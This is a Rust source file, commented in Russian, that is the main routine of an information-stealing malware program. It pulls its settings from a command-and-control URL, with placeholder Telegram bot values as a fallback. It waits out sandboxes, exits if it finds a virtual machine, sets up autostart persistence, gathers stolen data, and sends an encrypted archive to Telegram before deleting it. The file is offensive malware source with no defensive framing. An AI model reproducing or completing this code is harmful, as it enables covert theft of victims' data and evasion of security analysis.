mod extractor;
mod archiver;
mod telegram;
mod persistence;

use std::env;
use std::thread;
use std::time::Duration;

// Резервная конфигурация, если C2 недоступен
const FALLBACK_BOT_TOKEN: &str = "ТВОЙ_РЕЗЕРВНЫЙ_ТОКЕН_БОТА";
const FALLBACK_CHAT_ID: &str = "ТВОЙ_РЕЗЕРВНЫЙ_CHAT_ID";
const C2_CONFIG_URL: &str = "https://твой-домен.com/config.json";

#[derive(serde::Deserialize, Debug)]
struct Config {
    bot_token: String,
    chat_id: String,
}

fn fetch_config() -> Config {
    let client = reqwest::blocking::Client::builder()
        .user_agent("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap_or_default();

    match client.get(C2_CONFIG_URL).send() {
        Ok(resp) => {
            if let Ok(config) = resp.json::<Config>() {
                return config;
            }
        }
        Err(_) => {}
    }
    
    // Fallback, если сервер недоступен
    Config {
        bot_token: FALLBACK_BOT_TOKEN.to_string(),
        chat_id: FALLBACK_CHAT_ID.to_string(),
    }
}

fn main() {
    // 1. Анти-анализ: задержка для обхода быстрых песочниц
    thread::sleep(Duration::from_secs(3));

    // 2. Проверка окружения (VM, Debug)
    if extractor::is_sandboxed() {
        std::process::exit(0);
    }

    // 3. Получаем актуальную конфигурацию
    let config = fetch_config();

    // 4. Устанавливаем персистентность (автозагрузку)
    persistence::establish();

    // 5. Запускаем основную логику в отдельном потоке, чтобы не блокировать процесс
    thread::spawn(move || {
        // Собираем данные
        let stolen_data = extractor::gather_all();
        
        if stolen_data.is_empty() {
            return; // Нечего красть, тихий выход
        }

        // Архивируем и шифруем
        let archive_path = archiver::create_encrypted_zip(stolen_data);
        
        if let Some(path) = archive_path {
            // Отправляем в Telegram
            telegram::send_file(&config.bot_token, &config.chat_id, &path);
            
            // Зачищаем следы на диске после успешной отправки
            let _ = std::fs::remove_file(&path);
        }
    });

    // 6. Маскировка: если это Windows, можно попытаться открыть легитимный файл-приманку
    // если бинарник был запущен как дроппер (реализуется в отдельной логике дроппера)
}